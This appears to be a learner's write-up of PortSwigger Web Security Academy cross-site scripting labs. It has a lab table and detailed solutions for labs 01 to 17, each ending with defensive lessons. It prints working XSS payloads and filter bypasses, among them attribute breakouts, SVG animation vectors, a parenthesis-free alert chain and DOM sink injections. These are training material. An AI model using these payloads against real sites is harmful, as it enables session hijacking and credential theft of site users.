---
layout: default
title: "PortSwigger — Cross-Site Scripting"
permalink: /write-ups/portswigger/cross-site-scripting/
---

# PortSwigger — Cross-Site Scripting

## Overview

This page documents my notes and write-ups from the **Cross-Site Scripting (XSS)** module of PortSwigger Web Security Academy.

Cross-site scripting is a web vulnerability that lets an attacker execute JavaScript in another user's browser, in the security context of a trusted site. Where SQL injection subverts a query, XSS subverts the trust a browser places in the markup a site returns: injected input that the application reflects or stores is parsed as code rather than displayed as text, and from there the attacker inherits the victim's session, same-origin reach, and on-page privileges.

A useful way to frame the whole module is that **the injection context dictates the vector**. The same goal, run `alert(1)`, demands a completely different payload depending on where the input lands: between HTML tags, inside an attribute value, inside a JavaScript string, inside a template literal, or passed to a client-side DOM sink. Each context has its own "execution key": the one construct that flips inert text into running code. Blinding the keys of other contexts (escaping quotes, encoding angle brackets) does nothing if the key of *this* context is left open.

Two further threads run through the module:

- **Delivery and execution.** A working payload is only half the attack. Some vectors fire on load (`onload`, SMIL animation, `autofocus`); others require interaction (a click, an `accesskey`), and the impactful labs deliver cross-user: the code runs in a *victim's* browser, which is what turns a proof-of-concept `alert` into session hijacking, credential theft, or forced state-changing actions.
- **The parser is literal.** More dead ends came from how the browser tokenises bytes than from the injection logic itself: an unclosed tag that swallows its sibling, a `/` absorbed into an unquoted attribute value, an entity that is decoded at execution but not at inspection. The parser reads characters, not intent.

---

## Labs Covered and Main Technique

| # | Section | Lab | Difficulty | Main Technique |
| --- | --- | --- | --- | --- |
| 01 | Fundamentals | Reflected XSS into HTML context with nothing encoded | Apprentice | `<script>` into unencoded HTML |
| 02 | Fundamentals | Stored XSS into HTML context with nothing encoded | Apprentice | Stored `<script>` in a comment |
| 03 | Contexts — between tags | Reflected XSS into HTML context with most tags and attributes blocked | Practitioner | Intruder brute-force → `<body onresize>` via iframe |
| 04 | Contexts — between tags | Reflected XSS with all tags blocked except custom tags | Practitioner | Custom tag + `autofocus`/`tabindex`/`onfocus`; meta-refresh delivery |
| 05 | Contexts — between tags | Reflected XSS with some SVG markup allowed | Practitioner | `<svg><animateTransform onbegin>` SMIL event |
| 06 | Contexts — between tags | Reflected XSS with event handlers and href attributes blocked | Expert | `<animate attributeName=href>` sets `javascript:` |
| 07 | Contexts — attributes | Reflected XSS into attribute with angle brackets HTML-encoded | Apprentice | Break out of `value="..."` + handler |
| 08 | Contexts — attributes | Stored XSS into anchor href attribute with double quotes HTML-encoded | Apprentice | `javascript:` pseudo-protocol in `href` |
| 09 | Contexts — attributes | Reflected XSS in canonical link tag | Practitioner | `accesskey` on inert `<link>`; single-quote delimiters |
| 10 | Contexts — JavaScript | Reflected XSS into a JS string with single quote and backslash escaped | Practitioner | Break out of `<script>` with `</script>` |
| 11 | Contexts — JavaScript | Reflected XSS into a JS string with angle brackets HTML-encoded | Practitioner | Break the string: `'-alert(1)-'` (balance) |
| 12 | Contexts — JavaScript | Reflected XSS into a JS string with double quotes encoded and single quotes escaped | Practitioner | Escape-the-escape: `\';alert(1)//` |
| 13 | Contexts — JavaScript | Stored XSS into onclick event (quotes/backslash escaped) | Practitioner | Balance inside `track('...')`; entity decode on execute |
| 14 | Contexts — JavaScript | Reflected XSS into a template literal (all quotes/backtick escaped) | Practitioner | `${alert(1)}` interpolation |
| 15 | Contexts — JavaScript | Reflected XSS in a JavaScript URL with some characters blocked | Expert | Parens-free `alert` via `throw`/`onerror` + `toString` coercion; reuse the page's `fetch()` parens |
| 16 | DOM-based | DOM XSS in document.write sink using location.search | Apprentice | Break out of `src="..."` + `onload` |
| 17 | DOM-based | DOM XSS in innerHTML sink using location.search | Apprentice | `<img src=1 onerror>` into innerHTML |
| 18 | DOM-based | DOM XSS in jQuery href attribute sink using location.search | Apprentice | `javascript:` into `.attr('href')` |
| 19 | DOM-based | DOM XSS in document.write sink inside a select element | Practitioner | Close `</select>` to escape the parse context |
| 20 | DOM-based | DOM XSS in jQuery selector sink using a hashchange event | Practitioner | `$()` HTML detection; iframe `#` hashchange |
| 21 | DOM-based | DOM XSS in AngularJS expression (brackets/quotes encoded) | Practitioner | `{{$on.constructor('alert(1)')()}}` sandbox escape |
| 22 | DOM-based | Reflected DOM XSS | Practitioner | `eval` sink; `\"};alert(1)//` |
| 23 | DOM-based | Stored DOM XSS | Practitioner | Broken `escapeHTML` (first-occurrence replace) |
| 24 | Exploiting XSS | Exploiting XSS to steal cookies | Practitioner | Stored `fetch` exfil + runtime CSRF extraction |
| 25 | Exploiting XSS | Exploiting XSS to capture passwords | Practitioner | Fake login form + autofill + `onchange` |
| 26 | Exploiting XSS | Exploiting XSS to perform CSRF | Practitioner | Same-origin read of victim CSRF → change email |
| 27 | Dangling markup | Reflected XSS protected by very strict CSP, with dangling markup attack | Practitioner | Form hijacking (no `form-action` in CSP) |
| 28 | CSP | Reflected XSS protected by CSP, with CSP bypass | Expert | Policy injection via `report-uri` + `script-src-elem` |

---

# Lab 01 — Reflected XSS into HTML context with nothing encoded

## Objective

A reflected XSS vulnerability exists in the search functionality. The goal is to inject a payload that calls `alert`.

## Methodology

The search term is reflected directly into the response with no output encoding, inside the HTML body. Submitting a standard script payload in the search field was sufficient:

```
<script>alert('xss')</script>
```

The script executed on the results page, solving the lab.

## Finding

The input is concatenated into the HTML response and served back unencoded, so the browser parses the injected `<script>` as a real element. This is the baseline case: no filter, no encoding, a raw HTML context.

## Impact

With no encoding at all, the attacker has full control of the markup at the injection point. Any JavaScript can run in the victim's session: this simple case is the foundation the rest of the module complicates.

## Lesson Learned

The durable fix is context-aware output encoding: user input rendered in an HTML context must have `<`, `>`, and `&` encoded so it is displayed as text rather than parsed as markup.

---

# Lab 02 — Stored XSS into HTML context with nothing encoded

## Objective

A stored XSS vulnerability exists in the blog comment function. The goal is to store a payload that calls `alert` for every visitor who loads the post.

## Methodology

I submitted a script payload in the comment field of a blog post:

```
<script>alert('xss')</script>
```

The comment was stored and served back unencoded. Reloading the post executed the script, solving the lab.

## Finding

Unlike reflected XSS, the payload is persisted server-side and returned to every user who views the page, the attacker does not need to deliver a crafted link. The missing output encoding is the same root cause as Lab 01.

## Impact

Stored XSS is strictly more dangerous than reflected: it executes against every visitor automatically, with no social-engineering step. A single stored comment can compromise an entire readership.

## Lesson Learned

Encode on output in the HTML context, and treat stored content as untrusted at render time, data that was safe when written can still be malicious when displayed.

---

# Lab 03 — Reflected XSS into HTML context with most tags and attributes blocked

## Objective

A reflected XSS exists in the search function, but a WAF blocks most tags and attributes. The goal is to deliver a payload that calls `print()` in the victim's browser.

## Methodology

The input reflects inside an `<h1>`. I worked the filter in two stages with Burp Intruder, using the HTTP status code as the oracle (200 = allowed, 400 = blocked).

**Stage 1 — find an allowed tag.** Brute-forcing the tag list from the XSS cheat sheet, `<body>` came back as permitted.

**Stage 2 — find an allowed event handler on `<body>`.** Brute-forcing event handlers with the same oracle, the auto-firing handlers (`onload`, `onpageshow`) were blocked, but `onresize` was allowed.

Because `onresize` does not fire on its own, I built an exploit page with an external iframe that forces the embedded lab page to resize:

```html
<iframe src="https://LAB/?search=<body onresize=print()>" onload="this.style.width='100px'"></iframe>
```

The `search` payload is URL-encoded, and the iframe's own `onload` changes its width, which resizes the framed page and triggers the inner `onresize`. Delivered to the victim, this solved the lab.

## Finding

Tag and handler availability are independent variables, so they must be brute-forced independently: an allowed tag with no allowed handler is useless, and vice versa. The two-stage approach isolates each signal.

## Impact

`onresize` is an interaction-independent handler only if something changes the element's size, here the attacker supplies that trigger from a parent frame. The technique shows that a restrictive denylist can still be bypassed by composing an allowed tag with an allowed handler and engineering the firing condition externally.

## Lesson Learned

Denylists of tags and attributes are brittle, context-aware encoding is the real defense. The transferable method is the disciplined, one-variable-at-a-time brute force with a clear boolean oracle.

---

# Lab 04 — Reflected XSS into HTML context with all tags blocked except custom tags

## Objective

A reflected XSS exists in the search function, but all standard tags are blocked except custom (unrecognised) tags. The goal is to inject a custom tag that calls `alert(document.cookie)` automatically, in the victim's browser.

## Methodology

I confirmed the filter by testing `<script>` (blocked) and an arbitrary custom tag `<imaginary-tag>` (allowed, 200). A custom element is inert on its own, so I needed a handler that fires without a click. The cheat-sheet vector:

```
<xss autofocus tabindex=1 onfocus=alert(document.cookie)>
```

`tabindex` makes the custom element focusable, `autofocus` forces focus on load, and `onfocus` then fires the alert with no interaction.

The success criterion is the alert firing in the **victim's** browser, so a self-visit does not solve it, delivery via the exploit server is required. An `<iframe>` pointing at the lab failed ("refused to connect"), which I later diagnosed as the lab serving `X-Frame-Options` / `frame-ancestors` (anti-clickjacking). I switched to a top-level navigation redirect, which is not framed and so is unaffected:

```html
<meta http-equiv="refresh" content="0; url=https://LAB/?search=<xss autofocus tabindex=1 onfocus=alert(document.cookie)>">
```

With the payload URL-encoded, storing and delivering this solved the lab.

## Finding

A custom element is "a glorified span", it renders nothing special, but it is a real DOM node and inherits the full `HTMLElement` event machinery, so it accepts the same handlers as standard tags. The self-firing options for an inert element are `onfocus` (with `tabindex`+`autofocus` or a URL `#id`) and `onresize`. `onerror` only helps if the element loads a resource.

## Impact

The lab distinguishes *executing in your own browser* from *executing in the victim's*, and forces an understanding of framing: whether a page can be embedded is a property of the target's response headers. `alert(document.cookie)` stands in for session theft, making the custom-tag bypass a real session-hijack primitive.

## Lesson Learned

Encode on output, a denylist that forgets custom elements inherit event handlers is incomplete. The delivery insight, anti-frame headers push you from iframe to top-level redirect, recurs throughout the exploitation labs.

---

# Lab 05 — Reflected XSS with some SVG markup allowed

## Objective

A reflected XSS exists in the `search` parameter, with a filter that allows some SVG markup. The goal is to call `alert`.

## Methodology

Using the same status-code oracle as Lab 03: `<script>` was blocked, but `<svg>` passed. Sweeping event handlers, only `onbegin` was allowed. Critically, `onbegin` does not attach to `<svg>` itself, `begin` is an event of the SMIL animation child elements, and `<svg>` is only the stage. The animation element also had to pass the filter, so I ran a Burp Intruder Sniper over the inner tag with the SVG tag list: `<set>` was blocked, `<animateTransform>` was allowed.

```
<svg><animateTransform onbegin=alert(1) attributeName=transform dur=1s>
```

URL-encoded into `search`, the alert fired on load, solving the lab (the self-visit suffices, no victim or `document.cookie` required).

## Finding

SVG introduces a second vocabulary of tags and events that filters focused on HTML often ignore. SMIL animation events (`begin` / `onbegin`) auto-fire on load with no interaction and no `id`/fragment. Execution requires three elements to pass together: the `<svg>` container, a valid animation element, and the handler. Each animation element has minimum scaffold requirements, `<animateTransform>` specifically requires `attributeName=transform` (a fixed name, not an invented one) plus `dur`.

## Impact

The vector fires automatically and needs only the reflected URL, making it a clean self-contained reflected XSS. It also reinforces a subtlety: a handler passing the filter when tested on the container does not mean it executes there, it executes on the child animation element.

## Lesson Learned

Output encoding must account for SVG/SMIL, not just HTML tags. Methodologically, this lab reinforced reading the standard to know each animation element's required attributes before expecting it to fire.

---

# Lab 06 — Reflected XSS with event handlers and href attributes blocked

## Objective

A reflected XSS exists in the search function, but the application filters both event handler attributes and the `href` attribute. The goal is to call `alert`, which requires the victim to perform an action (a click).

## Methodology

The search term is reflected inside the page heading, within the element's text content:

```
<h1>0 search results for 'PAYLOAD'</h1>
```

Because the reflection lands in element content rather than inside an attribute or a script, injected tags are instantiated as real elements immediately, no breakout is required to reach a parsing context.

I confirmed both halves of the filter empirically. Brute-forcing the full list of event handlers returned a block on every one of them, and a literal `href` attribute was rejected as well. Testing container tags, `<svg>`, `<a>`, and `<animate>` all passed.

With every event handler unavailable, the vector cannot rely on an event firing on its own. Instead, I used a SMIL animation to write an attribute at runtime. An `<animate>` element animates an attribute of its **parent**, so nesting it inside an `<a>` and pointing `attributeName` at `href` sets the link's destination without the word `href` ever appearing as an attribute I typed, and without any handler:

```
<svg><a><animate attributeName=href values=javascript:alert(1) dur=1s /><text x=20 y=20>Click me</text></a></svg>
```

The `<text>` provides a visible, clickable region inside the `<a>`, clicking it navigates the `javascript:` URL the animation has written, firing the alert.

Three parsing pitfalls cost time and are worth recording:

- **Unclosed `<animate>`.** Without a self-closing `/>`, the following `<text>` is parsed as a *child* of `<animate>`. Animation elements render nothing, so the "Click me" label disappears. Self-closing `<animate>` makes `<text>` a sibling that renders.
- **The `/` absorbed into an unquoted value.** Written as `dur=1s/>` with no space, the `/` is treated as part of the unquoted attribute value (`dur="1s/"`) rather than as the self-closing solidus, so the tag never closes, reproducing the first bug. A space before `/>` (or quoting the value) fixes it.
- **`<text>` without coordinates.** A `<text>` with no `x`/`y` positions its baseline at `(0,0)`, drawing the glyphs above the visible canvas, so there is nothing to click. Coordinates such as `x=20 y=20` bring it into view.

## Finding

The filter blocks event-handler attribute *names* and the literal `href` attribute. SMIL's `attributeName` sidesteps both: it names the target attribute as a *value*, which the filter does not treat as dangerous, and the animation engine materialises the `href` at runtime. No event handler is involved, the trigger is the victim's click on an `<a>` whose destination is a `javascript:` URL.

## Impact

This is an interaction-dependent vector, in the same family as the `accesskey` link (Lab 09) and the `javascript:` anchor (Lab 08): the payload is inert until the user acts. There is no simulated victim in this lab, so the researcher's own click satisfies it, but in a real engagement the "Click me" element would be delivered on an exploit page with social-engineering framing. The broader point is that a filter which blocks handlers and `href` is still defeated by setting that same `href` through attribute animation.

## Lesson Learned

The durable defense is context-aware output encoding, not attribute denylists, the SVG/SMIL surface is large and an enumerated list will miss constructs like `attributeName`. The transferable skill is reading the parser literally: both failures here came from tokenisation, not from the injection idea, which worked the moment the markup was well-formed.

---

# Lab 07 — Reflected XSS into attribute with angle brackets HTML-encoded

## Objective

A reflected XSS exists in the search function, where the input is reflected inside an attribute value and angle brackets are HTML-encoded. The goal is to inject an attribute and call `alert`.

## Methodology

The input reflects inside the `value` of the search field:

```
<input type=text name=search value="PAYLOAD">
```

`<` and `>` are encoded to `&lt;`/`&gt;`, so a new tag cannot be opened, the payload is trapped inside the attribute. The quotes, however, are **not** encoded, so the escape is to close the `value` with `"` and append a handler. My first attempt failed:

```
" autofocus onfocus=alert()
```

The application's original closing quote was left orphaned, glued to the handler (`onfocus=alert()"`), breaking the handler's JavaScript syntax. I resolved it with a throwaway attribute to absorb the stray quote:

```
" autofocus onfocus=alert() id=x
```

The `id=x` acted as a "lightning rod": the orphan quote became `id=x"` (harmless), leaving `onfocus` clean. The alert fired, and the self-visit solved the lab.

## Finding

The same orphaned character is fatal inside an attribute (it breaks the handler's JS) yet harmless in loose HTML context. The `id=x` here is unrelated to the focus-triggering `#id` of other labs, it is simply a disposable attribute to consume the trailing quote, any name would do.

## Impact

This lab crystallises the idea that the injection *context* changes which characters are dangerous. The canonical solution uses a different way to discard the leftover, but the throwaway-attribute approach demonstrates the underlying reasoning: close the delimiter, add the handler, neutralise the orphan. Contrast with the classic `"><script>` (used when `<>` are not encoded): there the trailing `">` falls into harmless HTML context after the script has already run.

## Lesson Learned

Encode on output, including quotes, in attribute contexts. The transferable rule: when `<>` are encoded, you are confined to the attribute and must play by its syntax, escape the quote, add the handler, and account for the leftover delimiter.

---

# Lab 08 — Stored XSS into anchor href attribute with double quotes HTML-encoded

## Objective

A stored XSS exists in the blog comment function. The goal is to call `alert` when the comment author's name is clicked.

## Methodology

The comment form has four fields: comment, name, email, and **website**. The pivotal discovery is that the *website* field arms the vector, not the name: when the website field is filled, the application turns the author's name into a link:

```
<a href="WEBSITE_VALUE">NAME</a>
```

So the `href` context mentioned in the theory is fed by the website field. Testing the `name` field first showed it is rendered as escaped text (and visibly exposes the attempt). The payload in the website field:

```
javascript:alert(1)
```

Because `href` executes JavaScript through the `javascript:` scheme without breaking out of the attribute, the fact that double quotes are HTML-encoded is irrelevant, there is no quote to escape. It fires on click of the name, as the objective requires.

## Finding

`href` is a context that creates script on its own, via the `javascript:` pseudo-protocol, without interrupting the attribute value. The distinction between a field that becomes escaped text (`name`) and a field that becomes a link destination (`website`) is what makes the attack possible.

## Impact

Beyond execution, there is a tradecraft point: injecting into `name` displayed the raw payload and advertised the attempt, while `website` hid the vector inside a normal-looking link, a reminder to think about the trail an attack leaves, not only whether it runs.

## Lesson Learned

Sanitise URL attributes against dangerous schemes (`javascript:`, `data:`), not just against quote-breaking. Encoding quotes does nothing when the scheme itself is the vector.

---

# Lab 09 — Reflected XSS in canonical link tag

## Objective

A reflected XSS exists in the canonical link tag on the home page. The goal is to call `alert` via a crafted URL that the simulated user activates with a key combination.

## Methodology

The application builds the canonical URL from the current URL, reflecting the query string inside the `href` of:

```
<link rel="canonical" href='https://LAB/?INPUT'/>
```

The `href` is delimited by **single quotes**, the detail that decides the payload. `<>` are escaped, so no new tag can be opened and the `<link>` cannot be closed. Attributes can only be hung on the existing `<link>`. But `<link>` is inert (it lives in the `<head>`, is not clickable, fires no event on its own), so an `onclick` would never fire. The technique is the `accesskey` attribute, which defines a keyboard shortcut that activates the element, and activation fires `onclick` even on a normally non-clickable tag. The payload (values wrapped in single quotes):

```
/?'onclick='alert(1)'accesskey='X
```

The simulated user presses the combination (ALT+SHIFT+X on Chrome/Linux), firing the alert.

## Finding

The application encodes `<`, `>`, and `"`, but **not** `'`. Two consequences follow: the first `'` closes the `href` value (breaking the delimiter, exactly like closing a string in SQLi), and the subsequent `'` delimit the injected attribute values, because a double quote would be encoded and could not serve as a delimiter. Reconstructing the parse:

```
href='https://LAB/?' onclick='alert(1)' accesskey='X'/>
```

No space is needed between the injected attributes, a value's closing quote already separates one attribute from the next.

## Impact

This lab depends on empirically mapping which characters the filter encodes, then choosing the surviving delimiter. `accesskey` is a general technique for forcing "activation" of an inert element via the keyboard. The vector is interaction-dependent, so impact relies on the user performing the shortcut.

## Lesson Learned

Encode all quote characters, single and double, in attribute output. The reasoning skill is delimiter selection: test what the filter leaves untouched and build the payload around the character that survives.

---

# Lab 10 — Reflected XSS into a JavaScript string with single quote and backslash escaped

## Objective

A reflected XSS exists where the input is reflected inside a JavaScript string literal, with single quotes and backslashes escaped. The goal is to call `alert`.

## Methodology

The input lands inside an existing script:

```
var searchTerms = 'INPUT';
```

Already inside executable script, there is no tag or handler to open, only the string to break out of. But the defenses close that path: `'` becomes `\'` (a literal quote) and `\` becomes `\\` (defeating the classic `\'` trick). The turn is that `<` and `/` are **not** escaped, so instead of leaving the *string*, I left the entire `<script>` block by injecting a closing tag:

```
</script><img src=1 onerror=alert(1)>
```

The browser parses HTML before executing JavaScript, so it sees the injected `</script>` as the real end of the script block. The alert fired; the self-visit solved the lab.

## Finding

The HTML parser recognises `</script>` before the JavaScript runs, so the block can be terminated from inside a string. I tested a new `<script>` first and saw it not execute after parsing, then pivoted to `<img src=1 onerror=...>`, whose failure event is a more reliable trigger; `src=1` is invalid on purpose to force the error.

## Impact

This is the entry point to JavaScript-context XSS, and it shows that the HTML/JS parsing order can be weaponised: when string-breakout is blocked but `</script>` is reachable, closing the block sidesteps the string defenses entirely.

## Lesson Learned

Escaping string metacharacters is insufficient if the script-closing sequence is reachable in the same reflection. JavaScript string data should be encoded such that `</script>` cannot appear, and output should be placed so HTML parsing cannot terminate the block early.

---

# Lab 11 — Reflected XSS into a JavaScript string with angle brackets HTML-encoded

## Objective

A reflected XSS exists inside a JavaScript string assignment, with angle brackets HTML-encoded. The goal is to call `alert`.

## Methodology

The input lands in `var searchTerms = 'PAYLOAD';` inside a `<script>`. Because `<>` are encoded, `</script>` is unavailable (unlike Lab 10), so the string must be broken from inside:

```
'-alert(1)-'
```

This is the **balance** strategy: the first `'` closes the string, `-` is a binary operator that stitches `alert()` into a valid expression (forcing its evaluation), and the trailing `-'` balances the application's original orphan quote.

## Finding

Two strategies exist for leaving a JS string: **balance** (`'-alert(document.domain)-'`, where the operator forces evaluation without a syntax error) and **comment** (`';alert(document.domain)//`, where `;` ends the statement and `//` comments out the leftover `';`). The `//` is not an escape, it simply makes the engine ignore the rest of the line.

## Impact

A syntax error anywhere after the injection aborts the whole script, so the operator in the balance strategy is load-bearing, not decorative. The two strategies are the same dichotomy (balance vs comment the orphan) seen in the attribute labs, now expressed in a JavaScript context.

## Lesson Learned

Encoding angle brackets does not protect a JavaScript string context, the string itself must be escaped, or the value JavaScript-encoded. The transferable idea is choosing between balancing and commenting based on what follows the injection point.

---

# Lab 12 — Reflected XSS into a JavaScript string with double quotes encoded and single quotes escaped

## Objective

A reflected XSS inside a JavaScript string with stacked defenses: angle brackets and double quotes HTML-encoded, and single quotes escaped. The goal is to call `alert`.

## Methodology

Same context as Lab 11. Angle brackets block `</script>`, double quotes are encoded, and the application prefixes `'` with `\` (making `\'`, a literal quote that does not close the string). But the backslash itself is **not** escaped by the application. The payload:

```
\';alert(1)//
```

In the final HTML this becomes `var searchTerms = '\\';alert(1)//';`. The leading `\\` is two backslashes: mine (passed through raw) plus the one the application added before my quote. In JavaScript `\\` is a single literal backslash, so the backslash the application would have used to escape my quote is consumed escaping *my* backslash, leaving the quote unescaped and free to close the string. The parse is then: `'` opens, `\\` is a literal backslash, `'` closes, `;` ends the statement, `alert(1)` runs, `//` comments the leftover `';`.

## Finding

When the quote is escaped, the move is not to "escape harder" but to turn the application's own escaping mechanism against it: offer a backslash for the application's backslash to consume, freeing the quote. This is the comment strategy with a backslash prefix to defeat the escape.

## Impact

This is a level above Lab 11: the defense (backslash-escaping) is used against itself. It demonstrates that character-escaping can be unwound when the escape character is not itself escaped.

## Lesson Learned

If you escape quotes, you must also escape the escape character. The robust fix is JavaScript string encoding (or avoiding reflection into script), not ad-hoc backslash insertion.

---

# Lab 13 — Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

## Objective

A stored XSS exists where the comment author's website populates an `onclick` handler. The goal is to call `alert` when the author's name is clicked.

## Methodology

As in Lab 08, the website field becomes the author link, but now it also lands inside a JavaScript string in an `onclick`:

```
<a href="URL" onclick="var tracker={track(){}};tracker.track('URL')">
```

The input falls in two places, the `href` and the `track('...')` string  and the exploited vector is the `onclick` string. A prerequisite I discovered: the website field requires a valid URL or the comment is rejected, so I embedded the payload at the end of a real URL. The payload (decoded):

```
https://LAB/post?postId=7'-alert(1)-'
```

submitted as `...postId=7&apos;-alert(1)-&apos;`. This is the **balance** strategy, firing on click of the author's name.

## Finding

Two subtleties resolved here. First, the attribute appears HTML-encoded in view-source (`&apos;`), but attribute values are entity-decoded when the browser executes the handler, so on click the JS receives real quotes that break the `track()` string, two "views" of the same text, encoded (inspection) versus decoded (execution). Second, balance is chosen over comment *because of what follows the injection*: the payload sits inside `tracker.track(...)`, so `';alert(1)//` would comment out the closing `)` and break the block, whereas `-...-` keeps everything as one expression inside the parentheses.

## Impact

The argument of `track` becomes `'https://...postId=' - alert(1) - ''`: the leading `-` is essential, binding the preceding string to the alert in a valid arithmetic expression. Without it, two adjacent values would be a syntax error. Both `-` are required.

## Lesson Learned

The choice between balance and comment is dictated by the syntax that follows the injection point, comment is dangerous when there is important syntax (like a closing parenthesis) downstream. The real fix remains encoding and avoiding reflection into inline handlers.

---

# Lab 14 — Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped

## Objective

A reflected XSS inside a JavaScript template literal, with an extensive set of characters Unicode-escaped. The goal is to call `alert`.

## Methodology

The input lands in a template literal (backticks):

```
var message = `0 search results for 'INPUT'`;
```

Probing with `<>/` and a backtick showed everything escaped to Unicode in the response (`\u003c`, `\u0060`, `\u0027`, …). The defenses cover `<>`, `'`, `"`, `\`, and the backtick, but the payload needs none of them:

```
${alert(1)}
```

The alert fired. The self-visit solved the lab.

## Finding

A template literal has interpolation: whatever sits inside `${}` is a JavaScript *expression* that is evaluated, not text (`` `${2+2}` `` yields "4"). None of the payload characters (`$ { alert ( 1 ) }`) is on the blocklist. The extensive defense list is useless because it forgot the one construct that makes template literals dangerous, the interpolation key.

## Impact

Unlike a normal string, you do not break *out* of a template literal: `${}` executes from *inside* it. Escaping the quotes and backtick only prevents leaving the string, the interpolation window was left open.

## Lesson Learned

Each context defines its own execution key, for a template literal that key is `${}`. Blinding the keys of other contexts does not protect this one. Avoid reflecting user input into template literals, and encode `$` / `{` where it is unavoidable.

---

# Lab 15 — Reflected XSS in a JavaScript URL with some characters blocked

## Objective

A reflected XSS where the input is reflected into a `javascript:` URL with several characters blocked. The goal is to call `alert`, which requires the victim to click the link.

## Methodology

On every blog post, the "Back to Blog" link is a `javascript:` URL, and the `postId` is reflected inside the body string of a `fetch` call within it:

```
<a href="javascript:fetch('/analytics', {method:'post',body:'/post?postId=2&'}).finally(_ => window.location = '/')">Back to Blog</a>
```

Two contexts are stacked: HTML (the `href` attribute) and JavaScript (the `javascript:` scheme, which executes on click). Probing the filter: `"`, `/`, and `}` are not encoded, `<>` are encoded, `'` and `;` are HTML-encoded and `()` is not encoded but **stripped**: removed from the response entirely.

The decisive distinction is **encoded vs stripped**. HTML-entity-encoded characters (`&#39;`, etc.) are decoded when the browser reads the `href` and executes the `javascript:` URL on click, the same entity-decode-at-execution seen in the stored `onclick` lab (Lab 13). So `'`, `;`, and `}` are usable at execution despite looking encoded. Parentheses are different: once stripped, they cannot be recovered, so `()` is genuinely unavailable.

That rules out both obvious moves. A direct `alert(...)` is impossible (no parens), and escaping the `href` with `"` is a dead end: you land in the `<a>` tag, where `<>` is encoded (can't open or close tags) and `()` is gone (can't call anything). The path is to stay inside the `javascript:` URL and reuse the parentheses the page already provides: the `fetch( ... )` call.

**Firing without parentheses.** Make the engine call the function for you. Assign `onerror = alert` and `throw` an uncaught value: the browser invokes `onerror` automatically, passing the thrown value as the argument. Since `throw` is a statement (not a valid function argument), wrap it in an arrow function `x=>{throw ...}`, a single-parameter arrow needs no parentheses around its parameter. To invoke that function without `()`, override `toString` with it and force a string coercion: `window + ''` calls `window.toString()`, running the function.

**Preserving structure (balance, not comment).** Because `)` is stripped, the closing parenthesis of `fetch(` cannot be reproduced, so it must be preserved. Commenting the tail with `//` would delete it and break the parse, so the payload balances the trailing `'}).finally(...)` instead.

Payload (the `postId` value, decoded):

```
'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'
```

(`/**/` is an empty comment used as a separator, so `throw` and `onerror` don't merge into one token, a space would also work.)

The line the engine parses on click:

```js
fetch('/analytics', {method:'post',body:'/post?postId='},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'&'}).finally(_ => window.location = '/')
```

Each injected piece becomes a `fetch` argument:

- `{method:'post',body:'/post?postId='}` — the `'` closes the `body` string early; the `}` closes the object.
- `x=x=>{throw/**/onerror=alert,1337}` — defines the arrow function.
- `toString=x` — overrides the global `toString`.
- `window+''` — the trigger; **the alert fires here**, during argument evaluation, before `fetch` is even called.
- `{x:'&'}` — the injected `{x:'` plus the template's leftover `&'`, a throwaway object purely for syntax.
- The original `)` closes `fetch`, the `.finally(...)` never runs, because the `throw` aborts execution first — it only needs to exist for the parse to pass.

Delivery is via the exploit server (a redirect to the crafted URL, URL-encoded for transport); the payload fires on the victim's click of the link.

## Finding

The core constraint is the stripped `()`: with no parentheses obtainable, a function can only be invoked through engine-driven mechanisms — an uncaught `throw` into an `onerror` handler, and implicit `toString` coercion via string concatenation. Every parenthesis in the final line belongs to the page's own `fetch()` and `.finally()`; the injected payload contains none.

## Impact

This lab pairs a filter-evasion insight, HTML-entity-encoded characters revive when the `javascript:` URL is decoded at execution, while stripped characters are gone for good, with two parenthesis-free invocation primitives. Both primitives are genuine filter-bypass tools, not CTF curiosities: any filter that blocks parentheses assumes the attacker must call a function explicitly, and these let the engine do the calling instead.

## Lesson Learned

Encode user input placed into a `javascript:` URL, and avoid reflecting into one at all where possible, the `href` is a JavaScript execution context, and a character filter there is brittle because HTML entities decode back at execution. The transferable offensive lessons: distinguish *stripped* from *encoded* (one is recoverable, the other is not), and when `(` is forbidden, look for parentheses the target already hands you rather than trying to produce your own.

---

# Lab 16 — DOM XSS in document.write sink using source location.search

## Objective

A DOM-based XSS exists where client-side script passes a URL parameter to `document.write`. The goal is to call `alert`.

## Methodology

The page contains inline script:

```js
function trackSearch(query){
  document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
}
var query = (new URLSearchParams(window.location.search)).get('search');
if(query){ trackSearch(query); }
```

The source is `location.search` (parameter `search`); the sink is `document.write`, concatenating `query` raw into the `src` of an `<img>`. I located the reflection in the live DOM (Elements panel), then broke out of the `src` attribute and hung a handler:

```
" onload="alert(1)
```

I used `onload` rather than `onerror` because the `src` remains a valid image (`tracker.gif`), so it loads and `onload` fires.

## Finding

The vulnerability lives entirely in client-side JavaScript: the server response is identical for benign and malicious input. View-source is useless here, the injected node only exists in the live DOM, so the Elements panel (and the Sources panel to confirm the sink) is the right tool.

## Impact

DOM XSS can exist even when the server performs correct encoding, because the dangerous assembly happens in the browser. The root cause is string concatenation into a markup producing sink without sanitisation. The fix is `encodeURIComponent(query)` or building the node with `createElement` + `setAttribute`.

## Lesson Learned

Audit client-side code for sources flowing into sinks. `document.write` with concatenated input is a canonical DOM-XSS sink.

---

# Lab 17 — DOM XSS in innerHTML sink using source location.search

## Objective

A DOM-based XSS exists where a URL parameter is written to an element's `innerHTML`. The goal is to call `alert`.

## Methodology

Inline script:

```js
function doSearchQuery(query){
  document.getElementById('searchMessage').innerHTML = query;
}
var query = (new URLSearchParams(window.location.search)).get('search');
if(query){ doSearchQuery(query); }
```

The source is `location.search` (parameter `search`), and the sink is `.innerHTML` of a `<span>`. The payload:

```
test<img src=1 onerror="alert(1)">
```

An invalid `src` forces the `onerror` to fire.

## Finding

`innerHTML` parses the assigned string as HTML, but a `<script>` inserted via `innerHTML` does **not** execute (per the HTML5 spec), so the vector is always an element plus an event handler (`img onerror`, `svg onload`), never a bare `<script>`.

## Impact

`innerHTML` is one of the most common DOM-XSS sinks precisely because developers reach for it to render dynamic content. The element-plus-handler pattern reliably executes where a script tag would be inert.

## Lesson Learned

Prefer `textContent` over `innerHTML` for untrusted data (it inserts as text, not markup), or sanitise with a vetted library before assignment.

---

